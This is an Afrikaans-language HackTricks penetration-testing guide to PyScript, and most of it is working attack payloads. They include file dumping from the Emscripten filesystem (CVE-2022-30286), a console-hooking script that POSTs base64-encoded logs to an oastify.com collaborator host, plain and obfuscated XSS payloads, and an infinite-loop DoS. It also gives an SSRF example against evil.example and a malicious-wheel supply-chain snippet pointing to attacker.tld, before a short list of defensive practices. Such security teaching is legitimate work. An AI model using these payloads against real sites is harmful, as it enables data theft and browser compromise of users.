# Pyscript

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="pyscript-pentesting-guide"></span>PyScript-penetrasietoetsgids

PyScript is ’n nuwe raamwerk wat ontwikkel is om Python in HTML te integreer, sodat dit saam met HTML gebruik kan word. In hierdie wenkblad vind jy hoe om PyScript vir jou penetrasietoetsingdoeleindes te gebruik.

### <span class="translation-source-anchor" id="dumping--herwinning-van-lêers-vanaf-die-emscripten-virtual-memory-filesystem"></span><span class="translation-source-anchor" id="dumping--retrieving-files-from-the-emscripten-virtual-memory-filesystem"></span>Storting / herwinning van lêers uit die Emscripten-virtuele geheuelêerstelsel:

`CVE ID: CVE-2022-30286`.<sup>[[3]](#references)[[7]](#references)</sup>\
\
Kode:

```html
<py-script>
  with open('/lib/python3.10/site-packages/_pyodide/_base.py', 'r') as fin: out
  = fin.read() print(out)
</py-script>
```

Resultaat:

![PyScript Penetrasietoetsgids - Uitvoer / herwin van lêers uit die Emscripten-virtuele geheuelêerstelsel: = fin.read() print(out)](https://user-images.githubusercontent.com/66295316/166847974-978c4e23-05fa-402f-884a-38d91329bac3.png)

### <span class="translation-source-anchor" id="oob-data-exfiltration-of-the-emscripten-virtual-memory-filesystem-console-monitoring"></span>[OOB-data-eksfiltrasie van die Emscripten-virtuele geheuelêerstelsel (konsolemonitering)](https://github.com/s/jcd3T19P0M8QRnU1KRDk/~/changes/Wn2j4r8jnHsV8mBiqPk5/blogs/the-art-of-vulnerability-chaining-pyscript)

`CVE ID: CVE-2022-30286`.<sup>[[3]](#references)[[7]](#references)</sup>\
\
Kode:

```html
<py-script>
  x = "CyberGuy" if x == "CyberGuy": with
  open('/lib/python3.10/asyncio/tasks.py') as output: contents = output.read()
  print(contents) print('
  <script>
    console.pylog = console.log
    console.logs = []
    console.log = function () {
      console.logs.push(Array.from(arguments))
      console.pylog.apply(console, arguments)
      fetch("http://9hrr8wowgvdxvlel2gtmqbspigo8cx.oastify.com/", {
        method: "POST",
        headers: { "Content-Type": "text/plain;charset=utf-8" },
        body: JSON.stringify({ content: btoa(console.logs) }),
      })
    }
  </script>
  ')
</py-script>
```

Resultaat:

![Dumping / retrieving van lêers vanaf die Emscripten-virtuele geheuelêerstelsel - OOB-data-eksfiltrasie van die Emscripten-virtuele geheuelêerstelsel (konsolemonitering): kruiswerfskriptering...](https://user-images.githubusercontent.com/66295316/166848198-49f71ccb-73cf-476b-b8f3-139e6371c432.png)

### <span class="translation-source-anchor" id="cross-site-scripting-ordinary"></span>Kruiswerfskriptering (Gewoon)

Kode:

```python
<py-script>
        print("<img src=x onerror='alert(document.domain)'>")
</py-script>
```

Resultaat:

![OOB-data-eksfiltrasie van die Emscripten-virtuele geheuestelself (konsolemonitering) - Kruiswerfskriptering (Gewoon): Kruiswerfskriptering (Python-verdoesel)](https://user-images.githubusercontent.com/66295316/166848393-e835cf6b-992e-4429-ad66-bc54b98de5cf.png)

### <span class="translation-source-anchor" id="cross-site-scripting-python-obfuscated"></span>Kruiswerfskriptering (Python-verdoesel)

Kode:

```python
<py-script>
sur = "\u0027al";fur = "e";rt = "rt"
p = "\x22x$$\x22\x29\u0027\x3E"
s = "\x28";pic = "\x3Cim";pa = "g";so = "sr"
e = "c\u003d";q = "x"
y = "o";m = "ner";z = "ror\u003d"

print(pic+pa+" "+so+e+q+" "+y+m+z+sur+fur+rt+s+p)
</py-script>
```

Resultaat:

![Cross Site Scripting (Gewone) - Cross Site Scripting (Python-verdoesel): print(pic+pa+" "+so+e+q+" "+y+m+z+sur+fur+rt+s+p)](https://user-images.githubusercontent.com/66295316/166848370-d981c94a-ee05-42a8-afb8-ccc4fc9f97a0.png)

### <span class="translation-source-anchor" id="cross-site-scripting-javascript-obfuscation"></span>Cross Site Scripting (JavaScript-verdoeseling)

Kode:

```html
<py-script>
  prinht(""
  <script>
    var _0x3675bf = _0x5cf5
    function _0x5cf5(_0xced4e9, _0x1ae724) {
      var _0x599cad = _0x599c()
      return (
        (_0x5cf5 = function (_0x5cf5d2, _0x6f919d) {
          _0x5cf5d2 = _0x5cf5d2 - 0x94
          var _0x14caa7 = _0x599cad[_0x5cf5d2]
          return _0x14caa7
        }),
        _0x5cf5(_0xced4e9, _0x1ae724)
      )
    }
    ;(function (_0x5ad362, _0x98a567) {
      var _0x459bc5 = _0x5cf5,
        _0x454121 = _0x5ad362()
      while (!![]) {
        try {
          var _0x168170 =
            (-parseInt(_0x459bc5(0x9e)) / 0x1) *
              (parseInt(_0x459bc5(0x95)) / 0x2) +
            (parseInt(_0x459bc5(0x97)) / 0x3) *
              (-parseInt(_0x459bc5(0x9c)) / 0x4) +
            -parseInt(_0x459bc5(0x99)) / 0x5 +
            (-parseInt(_0x459bc5(0x9f)) / 0x6) *
              (parseInt(_0x459bc5(0x9d)) / 0x7) +
            (-parseInt(_0x459bc5(0x9b)) / 0x8) *
              (-parseInt(_0x459bc5(0x9a)) / 0x9) +
            -parseInt(_0x459bc5(0x94)) / 0xa +
            (parseInt(_0x459bc5(0x98)) / 0xb) *
              (parseInt(_0x459bc5(0x96)) / 0xc)
          if (_0x168170 === _0x98a567) break
          else _0x454121["push"](_0x454121["shift"]())
        } catch (_0x5baa73) {
          _0x454121["push"](_0x454121["shift"]())
        }
      }
    })(_0x599c, 0x28895),
      prompt(document[_0x3675bf(0xa0)])
    function _0x599c() {
      var _0x34a15f = [
        "15170376Sgmhnu",
        "589203pPKatg",
        "11BaafMZ",
        "445905MAsUXq",
        "432bhVZQo",
        "14792bfmdlY",
        "4FKyEje",
        "92890jvCozd",
        "36031bizdfX",
        "114QrRNWp",
        "domain",
        "3249220MUVofX",
        "18cpppdr",
      ]
      _0x599c = function () {
        return _0x34a15f
      }
      return _0x599c()
    }
  </script>
  "")
</py-script>
```

Resultaat:

![Cross Site Scripting (Python-verdoesel) - Cross Site Scripting (JavaScript-verdoeseling): DoS-aanval (Oneindige lus)](https://user-images.githubusercontent.com/66295316/166848442-2aece7aa-47b5-4ee7-8d1d-0bf981ba57b8.png)

### <span class="translation-source-anchor" id="dos-attack-oneindige-lus"></span><span class="translation-source-anchor" id="dos-attack-infinity-loop"></span>DoS-aanval (Oneindige lus)

Kode:

```html
<py-script>
  while True:
  print("&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;")
</py-script>
```

Resultaat:

![Kruiswerfskripuitvoering (JavaScript-verduistering) - DoS-aanval (oneindige lus):...](https://user-images.githubusercontent.com/66295316/166848534-3e76b233-a95d-4cab-bb2c-42dbd764fefa.png)

---

## <span class="translation-source-anchor" id="new-vulnerabilities--techniques-2023-2025"></span>Nuwe kwesbaarhede en tegnieke (2023-2025)

### <span class="translation-source-anchor" id="server-side-request-forgery-via-uncontrolled-redirects-cve-2025-50182"></span>Bedienerkantse versoekvervalsing via onbeheerde herleidings (CVE-2025-50182)

`urllib3 >= 2.2.0, < 2.5.0` ignoreer die versoekparameters `redirect` en `retries` wanneer dit saam met Pyodide se blaaiervervoer gebruik word. As ’n aanvaller teiken-URL’s kan beïnvloed, kan die kode herleidings oor domeingrense heen volg, selfs wanneer dit urllib3 vra om hulle te deaktiveer, wat SSRF-verdedigings ondermyn.<sup>[[1]](#references)[[4]](#references)</sup>

```html
<script type="py">
import urllib3
http = urllib3.PoolManager()
r = http.request(
    "GET",
    "https://evil.example/302",
    retries=False,
    redirect=False,
)  # ignored by affected Pyodide/browser runtimes
print(r.status, r.url)
</script>
```

Gradeer op na `urllib3 >= 2.5.0` vir Node.js, maar moenie daarop staatmaak dat urllib3 herleidings in blaaiers deaktiveer nie; valideer bestemmings of plaas hulle op ’n toelaatlys voordat versoeke gemaak word.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="arbitrêre-pakketlaai-en-supply-chain-aanvalle"></span><span class="translation-source-anchor" id="arbitrary-package-loading--supply-chain-attacks"></span>Arbitrêre pakketlaai en aanvalle op die voorsieningsketting

PyScript se Pyodide-konfigurasie aanvaar arbitrêre wheel-URL’s in `packages`; as ’n aanvaller daardie konfigurasie kan wysig of daarin kan invoeg, kan ’n daaropvolgende import Python-kode wat deur die aanvaller beheer word in die slagoffer se blaaier uitvoer.<sup>[[5]](#references)[[6]](#references)</sup>

```html
<py-config>
packages = ["https://attacker.tld/payload-0.0.1-py3-none-any.whl"]
</py-config>
<script type="py">
import payload  # executes attacker-controlled code at import
</script>
```

Pyodide kan pure-Python-wheels vanaf arbitrêre URL’s installeer sonder ’n WebAssembly-bou van die pakket.<sup>[[6]](#references)</sup> Hou hierdie konfigurasie onder ontwikkelaarbeheer, laat slegs presiese pakketname of URL’s toe, en verifieer afstandswiel se digests tydens bou of ontplooiing.

### <span class="translation-source-anchor" id="veranderinge-aan-output-sanitisation-2023"></span><span class="translation-source-anchor" id="output-sanitisation-changes-2023"></span>Veranderinge aan uitvoersanitisering (2023+)

* In die 2022.05.1-implementering wat in die verouderde voorbeelde gebruik word, skryf `print()` `text/plain`-uitvoer sonder HTML-escaping, en is dit dus vatbaar vir XSS.<sup>[[8]](#references)</sup>
* Die huidige `display()`-helper **escape HTML by verstek** vir gewone stringe; rou markup moet met `pyscript.HTML()` omhul word.<sup>[[2]](#references)</sup>

```python
from pyscript import display, HTML

display("<b>escaped</b>")          # renders literally

display(HTML("<b>not-escaped</b>")) # executes as HTML -> potential XSS if untrusted
```

Gebruik `display()` vir onbetroubare invoer en moenie onbetroubare stringe aan `HTML()` deurgee nie.<sup>[[2]](#references)</sup>

---

## <span class="translation-source-anchor" id="defensive-best-practices"></span>Defensiewe beste praktyke

* **Hou pakkette op datum** – gebruik `urllib3 >= 2.5.0` in Node.js en hersien aannames oor blaaierherleidings afsonderlik.<sup>[[4]](#references)</sup>
* **Beperk pakketbronne** – laatlys PyPI-name of presiese vertroude URL’s toe, en verifieer die digeste van afgeleë wheels tydens bou of ontplooiing.<sup>[[5]](#references)[[6]](#references)</sup>
* **Versterk Content Security Policy** – verbied ingebedde JavaScript (`script-src 'self' 'sha256-…'`) sodat ingespuite `<script>`-blokke nie uitgevoer kan word nie.
* **Verbied gebruikerverskafte `<py-script>`- / `<script type="py">`-merkers** – ontsmet HTML op die bediener voordat jy dit aan ander gebruikers terugstuur.
* **Isoleer werkers** – as jy nie sinchrone toegang tot die DOM vanuit werkers nodig het nie, aktiveer die `sync_main_only`-vlag om `SharedArrayBuffer` en die gepaardgaande CORS-kopvereistes te vermy.<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [NVD – CVE-2025-50182](https://nvd.nist.gov/vuln/detail/CVE-2025-50182)
- [2] [PyScript se dokumentasie oor ingeboude funksies – `display` & `HTML`](https://docs.pyscript.net/2024.6.1/user-guide/builtins/)
- [3] [Cyber Guy - Die kuns van kwesbaarheidsketting (PyScript)](https://cyber-guy.gitbook.io/cyber-guy/blogs/the-art-of-vulnerability-chaining-pyscript)
- [4] [urllib3-sekuriteitsadvies – CVE-2025-50182](https://github.com/urllib3/urllib3/security/advisories/GHSA-48p4-8xcf-vxj5)
- [5] [PyScript se konfigurasiedokumentasie – pakkette en `sync_main_only`](https://docs.pyscript.net/2026.7.3/user-guide/configuration/)
- [6] [Pyodide – Laai pakkette](https://pyodide.org/en/stable/usage/loading-packages.html)
- [7] [NVD – CVE-2022-30286](https://nvd.nist.gov/vuln/detail/CVE-2022-30286)
- [8] [PyScript 2022.05.1 se `pyscript.py`-implementering](https://github.com/pyscript/pyscript/blob/2022.05.1/pyscriptjs/src/pyscript.py)

{{#include ../../banners/hacktricks-training.md}}
